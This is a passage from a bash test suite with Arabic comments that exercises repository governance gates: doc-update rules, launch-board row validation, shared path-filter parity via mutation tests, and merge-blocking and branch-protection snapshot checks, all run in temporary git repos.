# مُسيَّجةٍ، ومرَّت ستٌّ منها إلى main، لأنَّ الفحصَ كانَ يكتفي بوجودِ **سطرٍ
# مُضافٍ صحيحٍ** ولا يسألُ عنِ المنحرفِ إلى جانبِه. والسطرُ المنحرفُ بعدَ الدمجِ
# يخرُجُ من نطاقِ كلِّ diff تالٍ فلا يراهُ حارسٌ أبداً. فالبابُ يقيسُ الحالةَ الآنَ.
printf '\n### [2026-01-01] حالةُ اختبارٍ — صيغةٌ منحرفةٌ\n\n- **Work Item(s):** `%s`\n- **Why:** مُسيَّجٌ بشفرةٍ\n' "$ITEM_A" >> docs/16-progress/TASK_LOG.md
git add -A >/dev/null; git commit -qm "drifted work item format" >/dev/null
t "يرفضُ سطراً منحرفَ الصيغةِ ولو صحَّ سطرٌ مُضافٌ آخرُ" fail bash scripts/checks/require-doc-update.sh origin/main HEAD
git reset -q --hard HEAD~1

# ولا يُقاسُ النثرُ إعلاناً: البابُ يُقاسُ على **إعلانِ الحقلِ** (سطرٌ يبدأُ بهِ بعدَ
# علامةِ قائمةٍ اختياريّةٍ) لا على كلِّ ذكرٍ للحقلِ في جملةٍ تشرحُهُ — وإلّا لأسقطَ
# البابُ كلَّ وثيقةٍ توثِّقُ البابَ نفسَهُ. وهذا **تمييزٌ لا تخفيفٌ**: كلُّ سطرٍ
# منحرفٍ من السبعةِ المقيسةِ كانَ إعلاناً في أوّلِ سطرٍ، فلا يُفلِتُ واحدٌ منها.
printf '\n### [2026-01-01] حالةُ اختبارٍ — نثرٌ يذكرُ الحقلَ\n\n- **Work Item(s):** %s\n- **Why:** يشترطُ الحارسُ سطرَ `**Work Item(s):**` عارياً بلا تسييجٍ\n' "$ITEM_A" >> docs/16-progress/TASK_LOG.md
git add -A >/dev/null; git commit -qm "prose mentioning the field" >/dev/null
t "يقبلُ نثراً يذكرُ الحقلَ مُسيَّجاً ولا يخلطُهُ بإعلانٍ منحرفٍ" pass bash scripts/checks/require-doc-update.sh origin/main HEAD
git reset -q --hard HEAD~1

# حارس انحدار 3 (M0-12): مصيدةُ SIGPIPE كانت **باقيةً** في `require-doc-update.sh`
# عند فحصِ وجودِ TASK_LOG واللوحةِ في قائمةِ الملفّات (`printf | grep -Fxq`)، ولم يُعالَج
# في M0-11 إلّا موضعٌ واحدٌ في الملفِ نفسِه. والقائمةُ صغيرةٌ فالعيبُ احتماليٌّ: حالةٌ
# واحدةٌ تمرُّ غالباً، فيُشترط تكرارٌ مثلما في حارسِ اللوحة.
doc_stable=1
for _ in $(seq 1 40); do
  bash scripts/checks/require-doc-update.sh origin/main HEAD >/dev/null 2>&1 || doc_stable=0
done
t "قاعدة التوثيق تقبل حالةً صحيحةً في 40 تشغيلاً بلا تقلّب" pass test "$doc_stable" = "1"
git reset -q --hard HEAD~1

# حارس انحدار 2: نفسُ مصيدةِ SIGPIPE في `validate-launch-board.sh` (فحصُ مراجع
# TASK_LOG مقابل اللوحة). العيبُ احتماليٌّ لا حتميّ، فحالةٌ واحدةٌ لا تكفي: تُشغَّل
# البوّابةُ 40 مرّةً على لوحةٍ وسجلٍّ صحيحين، ويجب أن تنجح **كلَّها**.
printf '\n\033[1m[د2] ثباتُ مدقّقِ اللوحة (حارس SIGPIPE الثاني)\033[0m\n'
board_stable=1
for _ in $(seq 1 40); do
  bash scripts/checks/validate-launch-board.sh "$BOARD" >/dev/null 2>&1 || board_stable=0
done
t "مدقّق اللوحة يقبل لوحةً صحيحةً في 40 تشغيلاً بلا تقلّب" pass test "$board_stable" = "1"

printf '\n\033[1m[د3] بوّابةُ انتقاءِ اللوحة — صفٌّ يسقطُ من الفحصِ صامتاً (M5-13R)\033[0m\n'
# ── العطبُ المقيسُ فعلاً في 2026-09-14 ──────────────────────────────────────
# كلُّ فحوصِ `validate-launch-board.sh` (الحالةُ · دليلُ الإغلاقِ · التكرارُ) تعملُ
# على ناتجِ انتقاءٍ واحدٍ: `grep -E '^\| M[0-9]+-[0-9A-Za-z]+ \|'`. فصفٌّ معرِّفُهُ
# `M5-13-R` (شَرطتانِ) لا يُنتقى، فلا يُفحَصُ **أصلاً** — والحارسُ يخرجُ أخضرَ
# وهوَ لم ينظرْ في الصفِّ. والدليلُ الذي كشفَهُ: عدُّ العناصرِ المطبوعُ نقصَ
# واحداً عن عددِ صفوفِ اللوحةِ.
#
# ولا تكفي حالةٌ تُثبِتُ أنَّ الحارسَ يرفضُ المعرِّفَ المنحرفَ وحدَهُ؛ تُقاسُ
# ثلاثتُها: (١) يرفضُ المنحرفَ. (٢) يُبقي المطابقَ مقبولاً فلا يُشَدُّ على
# الصحيحِ. (٣) **الفحوصُ التالية تراهُ فعلاً** — أي أنَّ صفّاً منحرفاً بحالةٍ
# محظورةٍ لا يمرُّ، وهوَ ما كانَ يقعُ قبلَ الإصلاحِ.
GB="$T/board_gate"; mkdir -p "$GB"
board_head() {
  printf '# لوحة تنفيذ الإطلاق إلى 100%%\n\n## حالة الإصدار\n\nNO-GO\n\n## سجل عناصر التنفيذ\n\n'
  printf '| ID | عنصر العمل | المالك | التبعيات | الحالة | دليل الإغلاق |\n'
  printf '|---|---|---|---|---|---|\n'
}

{ board_head; printf '| M9-01 | بندٌ سليمٌ | Delivery | — | In Progress | — |\n'; } > "$GB/ok.md"
t "لوحة بمعرِّفٍ مطابقٍ تمرُّ (لا شدَّ على الصحيحِ)" pass \
  bash "$REPO_ROOT/scripts/checks/validate-launch-board.sh" "$GB/ok.md"

{ board_head; printf '| M9-01-R | شَرطتانِ — كانَ يسقطُ من الانتقاءِ | Delivery | — | In Progress | — |\n'; } > "$GB/two_hyphens.md"
t "يرفضُ معرِّفاً بشَرطتَينِ بدلَ تخطّيهِ صامتاً" fail \
  bash "$REPO_ROOT/scripts/checks/validate-launch-board.sh" "$GB/two_hyphens.md"

# **الدعوى الجوهريّةُ**: الصفُّ المنحرفُ يحملُ حالةً **محظورةً** (`Done` ليست في
# القائمةِ المُصرَّحةِ). قبلَ الإصلاحِ كانَ يمرُّ أخضرَ لأنَّهُ لم يُنتقَ أصلاً —
# أي أنَّ الحارسَ كانَ يُصادِقُ على حالةٍ لم يرَها.
{ board_head
  printf '| M9-01 | بندٌ سليمٌ | Delivery | — | Completed | PR #1 |\n'
  printf '| M9-02-X | منحرفٌ بحالةٍ محظورةٍ | Delivery | — | Done | — |\n'; } > "$GB/hidden_status.md"
t "صفٌّ منحرفٌ بحالةٍ محظورةٍ لا يُفلِتُ من فحصِ الحالةِ" fail \
  bash "$REPO_ROOT/scripts/checks/validate-launch-board.sh" "$GB/hidden_status.md"

# وصيغُ انحرافٍ أخرى تسقطُ من **بدايةِ السطرِ** أيضاً، فالفحصُ على خانةِ
# المعرِّفِ لا على بدايةِ السطرِ: معرِّفٌ مُسيَّجٌ بشفرةٍ، ومعرِّفٌ بمسافةٍ.
{ board_head; printf '| `M9-01` | مُسيَّجٌ بشفرةٍ | Delivery | — | Completed | — |\n'; } > "$GB/ticked.md"
t "يرفضُ معرِّفاً مُسيَّجاً بشفرةٍ (وكانَ يُخفي Completed بلا دليلٍ)" fail \
  bash "$REPO_ROOT/scripts/checks/validate-launch-board.sh" "$GB/ticked.md"

{ board_head; printf '| M9 01 | مسافةٌ بدلَ الشَّرطةِ | Delivery | — | In Progress | — |\n'; } > "$GB/spaced.md"
t "يرفضُ معرِّفاً بمسافةٍ بدلَ الشَّرطةِ" fail \
  bash "$REPO_ROOT/scripts/checks/validate-launch-board.sh" "$GB/spaced.md"

# ولا يُطلَقُ الحارسُ على صفوفٍ ليست عناصرَ عملٍ: صفُّ فاصلٍ، وصفُّ جدولٍ آخرَ
# لا معرِّفَ فيهِ. وإلّا صارَ الإصلاحُ عائقاً يُلتَفُّ عليهِ بتعطيلِهِ.
{ board_head
  printf '| M9-01 | بندٌ سليمٌ | Delivery | — | In Progress | — |\n\n'
  printf '### جدولٌ آخرُ\n\n| المخاطرة | الوصف |\n|---|---|\n| RISK-0001 | لا معرِّفَ عنصرِ عملٍ هنا |\n'; } > "$GB/other_table.md"
t "لا يُنذِرُ على جدولٍ آخرَ لا معرِّفاتِ عملٍ فيهِ" pass \
  bash "$REPO_ROOT/scripts/checks/validate-launch-board.sh" "$GB/other_table.md"

# ── M0-39: التقابلُ معَ السجلِّ لا يتعلَّقُ بمجلَّدِ العملِ ────────────────────
# العطبُ المقيسُ بحكمِ CI (34877713456): الحارسُ يقرأُ اللوحةَ من الوسيطِ ثمَّ
# يُقابِلُها بـ`docs/16-progress/TASK_LOG.md` **بمسارٍ نسبيٍّ ثابتٍ**. فمن جذرِ
# المستودعِ قُوبِلَ سجلُّ الحقيقةِ بلوحةٍ اصطناعيّةٍ (فأحمرُ بلا معنى)، ومن أيِّ
# مجلَّدٍ آخرَ سقطَ التقابلُ **صامتاً**. وثلاثتُها تُقاسُ:
mkdir -p "$GB/sib"
{ board_head; printf '| M9-01 | بندٌ سليمٌ | Delivery | — | In Progress | — |\n'; } > "$GB/sib/LAUNCH_EXECUTION_BOARD.md"
printf '# سجل\n\n- **Work Item(s):** M9-01\n' > "$GB/sib/TASK_LOG.md"

# (١) اللوحةُ الاصطناعيّةُ تُقابَلُ بسجلِّها الشقيقِ لا بسجلِّ المستودعِ — ومن
#     **جذرِ المستودعِ** بالذاتِ، وهوَ المجلَّدُ الذي كانَ يُحمِّرُها في CI.
t "لوحةٌ اصطناعيّةٌ تُقابَلُ بسجلِّها الشقيقِ لا بسجلِّ المستودعِ (من الجذرِ)" pass \
  bash -c 'cd "$1" && bash scripts/checks/validate-launch-board.sh "$2"' _ "$REPO_ROOT" "$GB/sib/LAUNCH_EXECUTION_BOARD.md"

# (٢) والتقابلُ **يرفضُ** معرِّفاً في السجلِّ الشقيقِ غائباً عن اللوحةِ — من أيِّ
#     مجلَّدِ عملٍ: فحصٌ لا يُعطِّلُهُ `cd`.
printf '# سجل\n\n- **Work Item(s):** M9-77\n' > "$GB/sib/TASK_LOG.md"
t "معرِّفٌ في السجلِّ غائبٌ عن اللوحةِ يُرفَضُ من جذرِ المستودعِ" fail \
  bash -c 'cd "$1" && bash scripts/checks/validate-launch-board.sh "$2"' _ "$REPO_ROOT" "$GB/sib/LAUNCH_EXECUTION_BOARD.md"
t "المعرِّفُ الغائبُ يُرفَضُ كذلكَ من مجلَّدٍ آخرَ (لا تعطيلَ بـcd)" fail \
  bash -c 'cd / && bash "$1/scripts/checks/validate-launch-board.sh" "$2"' _ "$REPO_ROOT" "$GB/sib/LAUNCH_EXECUTION_BOARD.md"

# (٣) وغيابُ السجلِّ الشقيقِ عن لوحةٍ باسمِ لوحةِ المستودعِ **إخفاقٌ لا تخطٍّ**:
#     فحصٌ إلزاميٌّ لا يُسكِتُهُ ملفٌّ ناقصٌ.
mkdir -p "$GB/nolog"
{ board_head; printf '| M9-01 | بندٌ سليمٌ | Delivery | — | In Progress | — |\n'; } > "$GB/nolog/LAUNCH_EXECUTION_BOARD.md"
t "لوحةُ مستودعٍ بلا سجلٍّ شقيقٍ تُخفِقُ ولا تتخطّى (fail-closed)" fail \
  bash -c 'cd / && bash "$1/scripts/checks/validate-launch-board.sh" "$2"' _ "$REPO_ROOT" "$GB/nolog/LAUNCH_EXECUTION_BOARD.md"

# (٤) واللوحةُ الحقيقيّةُ تظلُّ خضراءَ ومُقابَلةً فعلاً من مجلَّدٍ أجنبيٍّ — والرسالةُ
#     تذكرُ مسارَ السجلِّ الذي قُوبِلَ، فلا تُعلَنُ مطابقةٌ لم تُقَسْ.
t "اللوحةُ الحيّةُ تُقابَلُ بسجلِّها من مجلَّدٍ أجنبيٍّ وتُعلِنُ مسارَهُ" pass \
  bash -c 'cd / && out="$(bash "$1/scripts/checks/validate-launch-board.sh" "$1/docs/16-progress/LAUNCH_EXECUTION_BOARD.md")" && grep -q "docs/16-progress/TASK_LOG.md تطابق" <<< "$out"' _ "$REPO_ROOT"

# والدعوى الأخيرةُ على **اللوحةِ الحقيقيّةِ**: عددُ العناصرِ المُنتقاةِ يساوي
# عددَ الصفوفِ الحاملةِ معرِّفاً. وتفاوتُهما هوَ العَرَضُ الذي كشفَ العطبَ أوّلاً.
selected="$(grep -cE '^\| M[0-9]+-[0-9A-Za-z]+ \|' "$BOARD" || true)"
idlike="$(awk -F'|' '/^\|/ { id=$2; gsub(/^ +| +$/, "", id); if (id ~ /M[0-9]/) c++ } END { print c+0 }' "$BOARD")"
t "كلُّ صفٍّ يحملُ معرِّفاً في اللوحةِ الحيّةِ مُنتقىً للفحصِ ($selected/$idlike)" pass \
  test "$selected" = "$idlike"

printf '\n\033[1m[هـ] تطابقُ قائمةِ السجلات المشتركة في مواضعها الثلاثة\033[0m\n'
# انحرافٌ حقيقيٌّ رُصد في M0-12: ثلاثةُ مواضعَ تُعلن ثلاثَ قوائم، فمَن اتَّبع الوثيقةَ
# رُفض دفعُه. هذه الحالةُ تمنع عودتَه.
t "القائمة واحدة في السكربتين والوثيقة" pass python3 "$REPO_ROOT/scripts/checks/lib/check-shared-ledgers.py" "$REPO_ROOT"

printf '\n\033[1m[هث] مرشِّحُ التغييراتِ ذاتِ المعنى — مصدرٌ واحدٌ لا نسختان (M0-15)\033[0m\n'

# لا تُقارَن هنا **نصوصُ** المرشِّحَين — فمقارنةُ النصِّ تمرُّ والسلوكُ مختلفٌ
# (ترتيبٌ أو هروبٌ أو مجموعةٌ إضافيةٌ)، وتفشل والسلوكُ واحدٌ. يُقارَن **الحكمُ**:
# لكلِّ بادئةٍ في المصدرِ الواحدِ يُبنى فرعٌ حقيقيٌّ بملفٍ تحتَها، ثمّ يُسأل المدقِّقان:
# أمرَّ أحدُهما ورفضَ الآخر؟ فذلك انحرافٌ حيٌّ مهما تشابه النصّان.
parity_check() {
  local lib="$T/scripts/checks/lib/meaningful-paths.sh"
  [[ -f "$lib" ]] || { echo "✗ المصدرُ الواحدُ غيرُ موجود: lib/meaningful-paths.sh"; return 1; }
  # shellcheck source=/dev/null
  source "$lib"
  local raw="${MEANINGFUL_PATHS#^(}"; raw="${raw%)}"
  local disagreements=0 tested=0
  local tok path rc_claim rc_doc
  while IFS= read -r tok; do
    [[ -n "$tok" ]] || continue
    # يُنزَع الهروبُ **قبلَ** التفريعِ: أوّلُ بادئةِ مجلَّدٍ مهروبةٍ (`\.github/`)
    # كانت تُبنى حرفيّاً بالشرطةِ المائلةِ فيُصنَع مسارٌ لا وجودَ له، فيمرُّ المدقِّقانِ
    # ويُعلَن «اختلافٌ» زائفٌ. (رُصد في M0-24.)
    tok="${tok//\\/}"
    if [[ "$tok" == */ ]]; then path="${tok}m0_15_probe.txt"; else path="${tok%$}"; fi
    git checkout -q -f -B test/parity origin-main
    mkdir -p "$(dirname "$path")" 2>/dev/null
    printf 'probe\n' >> "$path"
    git add -A >/dev/null; git commit -qm "parity probe $path" >/dev/null
    bash scripts/checks/validate-work-claims.sh origin/main HEAD >/dev/null 2>&1; rc_claim=$?
    bash scripts/checks/require-doc-update.sh  origin/main HEAD >/dev/null 2>&1; rc_doc=$?
    (( tested++ ))
    # المرجوّ: كلاهما يرفض (تغييرٌ ذو معنى بلا حجزٍ وبلا توثيق)
    if (( rc_claim == 0 || rc_doc == 0 )); then
      echo "✗ اختلافٌ على «$path»: validate-work-claims=$rc_claim · require-doc-update=$rc_doc"
      (( disagreements++ ))
    fi
  done <<< "${raw//|/$'\n'}"
  git checkout -q -f test/alpha
  git branch -qD test/parity >/dev/null 2>&1
  (( tested >= 8 )) || { echo "✗ لم يُقرأ المرشِّحُ أصلاً: جُرِّبت $tested بادئةً فقط"; return 1; }
  (( disagreements == 0 ))
}
t "المدقّقان يحكمان الحكمَ نفسه على كل بادئة" pass parity_check

# والحالةُ الثانية: إعادةُ كتابةِ المرشِّحِ حرفيّاً في أحدِ الملفَّينِ — وهو ما وقع فعلاً
# قبلَ M0-14 — تُكشَف. ولو كان العلاجُ حارسَ تطابقٍ نصِّيٍّ لما كشف هذا: النّصّانِ
# متطابقانِ والسلوكُ مختلفٌ لأنّ أحدَهما توقّف عن قراءةِ المصدرِ الواحد.
# والطفرةُ تُدفَن في **أساسِ** الفروعِ (`origin/main` الصناعيَّ) لا في شجرةِ العمل:
#   • لو وُضِعت في شجرةِ العملِ لمحاها أوّلُ `git checkout -f` داخلَ parity_check.
#   • ولو وُضِعت في فرعٍ يتفرّع منه المسبرُ لظهر `scripts/` في الفرقِ نفسِه،
#     فيُرفَض كلُّ مسبرٍ لأنّ فيه كوداً لا لأجلِ ما يُختبَر — وهو عينُ الخطأِ الذي
#     وقعت فيه حالتا M0-14 أوّلًا فمرّتا للسببِ الخطأ.
parity_regression() {
  local base_sha; base_sha="$(git rev-parse origin-main)"
  local rc=0
  git checkout -q -f -B test/mut origin-main
  python3 - "$T/scripts/checks/validate-work-claims.sh" <<'MUT'
import sys
p=sys.argv[1]; s=open(p).read()
old='MEANINGFUL="$MEANINGFUL_PATHS"'
assert old in s, "لم أجد سطرَ الإسنادِ من المصدرِ الواحد"
open(p,'w').write(s.replace(old, "MEANINGFUL='^(apps/|bots/|services/|packages/|infra/|scripts/)'",1))
MUT
  git add -A >/dev/null; git commit -qm "mutation: إعادة كتابة المرشّح محليّاً" >/dev/null
  git update-ref refs/remotes/origin/main HEAD
  git branch -f origin-main HEAD >/dev/null 2>&1
  parity_check >/dev/null 2>&1 || rc=1
  # إرجاعُ الأساسِ والشجرةِ إلى ما كانا عليه قبلَ الطفرة
  git update-ref refs/remotes/origin/main "$base_sha"
  git branch -f origin-main "$base_sha" >/dev/null 2>&1
  git checkout -q -f test/alpha
  git branch -qD test/mut >/dev/null 2>&1
  (( rc == 1 ))
}
t "إعادة كتابة المرشّح محليّاً تُكشَف" pass parity_regression

# ── [هث-3] خطُّ CI الحيُّ داخلَ المرشِّحِ (M0-24 · إغلاقُ RISK-0021) ──────────
# الحالةُ العامّةُ أعلاه تجرِّب كلَّ بادئةٍ **في المرشِّحِ**، فهي لا تكشف بادئةً
# **غائبةً** عنه: حذفُ `.github/` يُنقِص عددَ ما يُجرَّب ولا يُخفِق شيئاً. ولذلك
# تُسمّى هنا باسمِها: تعديلُ ملفِّ خطٍّ حيٍّ بلا حجزٍ وبلا توثيقٍ **يُرفَض**.
github_path_guarded() {
  local rc_claim rc_doc
  git checkout -q -f -B test/gh origin-main
  mkdir -p .github/workflows
  printf '\n# probe M0-24\n' >> .github/workflows/ci.yml
  git add -A >/dev/null; git commit -qm "probe: تعديلُ خطِّ CI بلا حجزٍ" >/dev/null
  bash scripts/checks/validate-work-claims.sh origin/main HEAD >/dev/null 2>&1; rc_claim=$?
  bash scripts/checks/require-doc-update.sh  origin/main HEAD >/dev/null 2>&1; rc_doc=$?
  git checkout -q -f test/alpha; git branch -qD test/gh >/dev/null 2>&1
  (( rc_claim != 0 && rc_doc != 0 ))
}
t "تعديلُ .github/workflows بلا حجزٍ يُرفَض" pass github_path_guarded

# وحالةُ الطفرةِ: تُسقِط البادئةَ من المصدرِ الواحدِ، فيجب أن **تنقلبَ** الحالةُ
# أعلاه إلى مرورٍ. ولولاها لكانت الحالةُ السابقةُ قد تخضرُّ لسببٍ آخرَ (كأن يرفضَ
# المدقِّقانِ كلَّ فرعٍ لعلّةٍ لا صلةَ لها بالمرشِّح).
github_path_mutation() {
  local base_sha rc=0; base_sha="$(git rev-parse origin-main)"
  git checkout -q -f -B test/ghmut origin-main
  python3 - "$T/scripts/checks/lib/meaningful-paths.sh" <<'MUT'
import sys
p=sys.argv[1]; s=open(p).read()
assert '|\\.github/' in s, "لم أجد بادئةَ .github في المصدرِ الواحد"
open(p,'w').write(s.replace('|\\.github/','',1))
MUT
  git add -A >/dev/null; git commit -qm "mutation: حذفُ .github من المرشّح" >/dev/null
  git update-ref refs/remotes/origin/main HEAD
  git branch -f origin-main HEAD >/dev/null 2>&1
  github_path_guarded >/dev/null 2>&1 || rc=1
  git update-ref refs/remotes/origin/main "$base_sha"
  git branch -f origin-main "$base_sha" >/dev/null 2>&1
  git checkout -q -f test/alpha; git branch -qD test/ghmut >/dev/null 2>&1
  (( rc == 1 ))
}
t "حذفُ .github من المرشّح يُكشَف" pass github_path_mutation

printf '\n\033[1m[هخ] منعُ الدمجِ — الحمايةُ تُطابق الخطَّ أو تُرفَض (M0-25)\033[0m\n'
# السؤالُ: **أيكشفُ الحارسُ وظيفةً في الخطِّ بلا سياقٍ مطلوبٍ يقابلُها؟** فالحمايةُ
# إعدادٌ خارجَ المستودعِ لا يملكُ سكربتٌ محلّيٌّ إثباتَ تفعيلِه، **والذي يملكُه
# المستودعُ** أن تُطابق لقطتُه المؤرَّخةُ وظائفَ خطِّه. وكلُّ حالةٍ هنا تبني
# مستودعاً صغيراً في `/tmp` وتُطفِّر ملفّاً واحداً، فلا يُلمَس المستودعُ نفسُه.
_mb_repo() { # → مسارُ مستودعٍ صغيرٍ صالحٍ (لقطةٌ مطابقةٌ + خطٌّ + مرجعٌ خامٌّ)
  local R; R="$(mktemp -d /tmp/gov_mb_XXXXXX)"
  ( cd "$R" && git init -q && git config user.email a@b && git config user.name t )
  mkdir -p "$R/.github/workflows" "$R/docs/12-testing/ev" "$R/scripts/checks"
  cat > "$R/.github/workflows/ci.yml" <<'YAML'
name: ci
on: [push]
jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - run: echo 1
  db-integration:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        include:
          - leg: identity
            db: wasla_test
    steps:
      - run: echo 1
YAML
  printf '{"m":"405"}\n' > "$R/docs/12-testing/ev/merge-405.json"
  python3 -c "
import json,sys
R=sys.argv[1]
json.dump({'schema':'wasla.merge-blocking/v1','provider':'github','repository':'x/y','branch':'main',
 'measured_at':'2026-09-05T00:00:00Z','measured_from':'GET /branches/main/protection',
 'protection':{'required_status_checks':{'strict':True,'contexts':['verify','db-integration (identity, wasla_test)']},'enforce_admins':True},
 'blocking_proofs':[{'pull_request':1,'http_status':405,'message':'1 of 2 required status checks are failing.','raw':'docs/12-testing/ev/merge-405.json'}]},
 open(R+'/docs/12-testing/MERGE_BLOCKING.json','w',encoding='utf-8'),ensure_ascii=False)
" "$R"
  cp "$REPO_ROOT/scripts/checks/validate-merge-blocking.sh" "$R/scripts/checks/"
  ( cd "$R" && git add -A >/dev/null && git commit -qm init >/dev/null )
  printf '%s' "$R"
}
_mb_run() { ( cd "$1" && bash scripts/checks/validate-merge-blocking.sh >/dev/null 2>&1; echo $? ); }
_mb_patch() { python3 -c "
import json,sys
p=sys.argv[1]+'/docs/12-testing/MERGE_BLOCKING.json'; d=json.load(open(p,encoding='utf-8'))
k,v=sys.argv[2],sys.argv[3]
if k=='admins': d['protection']['enforce_admins']=False
elif k=='proofs': d['blocking_proofs']=[]
json.dump(d,open(p,'w',encoding='utf-8'),ensure_ascii=False)
" "$1" "$2" x; }

mb_valid()      { local R rc; R="$(_mb_repo)"; rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 2 ]]; }
t "لقطةٌ مطابقةٌ ومُبرهَنةٌ ⇒ جزئيٌّ مُعلَنٌ (2) لا نجاحٌ مُجمَّلٌ" pass mb_valid

# **الحالةُ الجوهريّةُ:** وظيفةٌ جديدةٌ في الخطِّ بلا سياقٍ مطلوبٍ — وهي الطريقةُ
# الوحيدةُ التي يُفقَد بها المنعُ صامتاً بعدَ إثباتِه.
mb_new_job_unguarded() {
  local R rc; R="$(_mb_repo)"
  printf '  smoke:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo 1\n' >> "$R/.github/workflows/ci.yml"
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "وظيفةٌ في الخطِّ بلا سياقٍ مطلوبٍ تُرفَض" pass mb_new_job_unguarded

mb_admins_off() { local R rc; R="$(_mb_repo)"; _mb_patch "$R" admins; rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]; }
t "enforce_admins معطَّلاً يُرفَض (المالكُ يتجاوزُ الحارسَ)" pass mb_admins_off

mb_no_proof() { local R rc; R="$(_mb_repo)"; _mb_patch "$R" proofs; rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]; }
t "لقطةٌ بلا برهانِ رفضٍ 405 تُرفَض (دعوى بلا قياسٍ)" pass mb_no_proof

mb_dead_proof_ref() {
  local R rc; R="$(_mb_repo)"; rm -f "$R/docs/12-testing/ev/merge-405.json"
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "مرجعُ برهانِ الرفضِ الميتُ يُرفَض" pass mb_dead_proof_ref

# وسؤالٌ حَيٌّ مطابقٌ يرفعُ الحكمَ إلى 0 — وإلّا لبقيَ «جزئيّاً» أبداً مهما قِيس.
mb_live_match() {
  local R rc; R="$(_mb_repo)"
  printf '%s\n' '{"required_status_checks":{"strict":true,"contexts":["verify","db-integration (identity, wasla_test)"]},"enforce_admins":{"enabled":true}}' > "$R/live.json"
  rc="$( cd "$R" && WASLA_PROTECTION_JSON="$R/live.json" bash scripts/checks/validate-merge-blocking.sh >/dev/null 2>&1; echo $? )"
  rm -rf "$R"; [[ "$rc" == 0 ]]
}
t "سؤالٌ حَيٌّ مطابقٌ يرفعُ الحكمَ إلى نجاحٍ كاملٍ" pass mb_live_match

mb_live_drift() {
  local R rc; R="$(_mb_repo)"
  printf '%s\n' '{"required_status_checks":{"strict":true,"contexts":["verify"]},"enforce_admins":{"enabled":true}}' > "$R/live.json"
  rc="$( cd "$R" && WASLA_PROTECTION_JSON="$R/live.json" bash scripts/checks/validate-merge-blocking.sh >/dev/null 2>&1; echo $? )"
  rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "حمايةٌ حيّةٌ انحرفت عن اللقطةِ تُرفَض" pass mb_live_drift

# ── M0-29: الحارسُ لا يطمأنُّ حينَ تغيبُ الحمايةُ ────────────────────────
# العيبُ المقيسُ 2026-09-13: قُيِسَ أنَّ `main` غيرُ محميٍّ (protected=false)،
# وكانَ الحارسُ يخرُجُ `2` برسالةِ «الأبوابُ نجحت … ولم تُسألِ الواجهةُ حيّاً»
# — والرسالةُ كاذبةٌ: الواجهةُ سُئلت وأجابت بالنفيِ. فهذه الحالاتُ تقُفلُ
# الطريقَ: قياسٌ سلبيٌّ يُسقِطُ، ولا يُقبَلُ إلّا بسطرِ خطرٍ مالكٍ مؤرَّخٍ سارٍ.
_mb_risk() { # $1=repo $2=id $3=status $4=review
  mkdir -p "$1/docs/07-security"
  printf 'RISK-BLOCK\n```text\n%s | sev:critical | owner:@t | opened:2026-09-13 | review:%s | status:%s | ref:docs/12-testing/ev/merge-405.json | حالةُ اختبارٍ\n```\n' \
    "$2" "$4" "$3" > "$1/docs/07-security/RISK_REGISTER.md"
}
_mb_livechecks() { # $1=repo $2=protected(true|false) $3=accepted_risk(""=لا شيء) $4=raw
python3 -c "
import json,sys
p=sys.argv[1]+'/docs/12-testing/MERGE_BLOCKING.json'; d=json.load(open(p,encoding='utf-8'))
c={'measured_at':'2026-09-13T17:00:00Z','measured_from':'GET /branches/main','protected':sys.argv[2]=='true','raw':sys.argv[4]}
if sys.argv[3]: c['accepted_risk']=sys.argv[3]
d['live_checks']=[c]
json.dump(d,open(p,'w',encoding='utf-8'),ensure_ascii=False)
" "$1" "$2" "$3" "$4"; }

mb_neg_no_risk() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" false "" docs/12-testing/ev/merge-405.json
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "قياسٌ حيٌّ يقولُ protected=false بلا خطرٍ يقبلُه يُسقِطُ البوّابةَ" pass mb_neg_no_risk

mb_neg_risk_absent() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" false RISK-9999 docs/12-testing/ev/merge-405.json
  _mb_risk "$R" RISK-0036 open 2099-01-01
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "إحالةٌ على خطرٍ ليسَ في السجلِّ تُسقِطُ" pass mb_neg_risk_absent

mb_neg_risk_expired() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" false RISK-0036 docs/12-testing/ev/merge-405.json
  _mb_risk "$R" RISK-0036 open 2000-01-01
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "مهلةُ الخطرِ المنقضيةُ تُسقِطُ البوّابةَ آليّاً" pass mb_neg_risk_expired

mb_neg_risk_closed() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" false RISK-0036 docs/12-testing/ev/merge-405.json
  _mb_risk "$R" RISK-0036 closed 2099-01-01
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "خطرٌ مُغلَقٌ لا يقبلُ غيابَ الحمايةِ" pass mb_neg_risk_closed

mb_neg_dead_raw() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" false RISK-0036 docs/12-testing/ev/nope.json
  _mb_risk "$R" RISK-0036 open 2099-01-01
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "مرجعُ القياسِ الحيِّ الميتُ يُرفَض" pass mb_neg_dead_raw

mb_neg_accepted() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" false RISK-0036 docs/12-testing/ev/merge-405.json
  _mb_risk "$R" RISK-0036 open 2099-01-01
  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 2 ]]
}
t "غيابٌ مقبولٌ بخطرٍ سارٍ يُعلَنُ جزئيّاً (2) ولا يُجمَّلُ نجاحاً" pass mb_neg_accepted

mb_pos_protected() {
  local R rc; R="$(_mb_repo)"
  _mb_livechecks "$R" true "" docs/12-testing/ev/merge-405.json
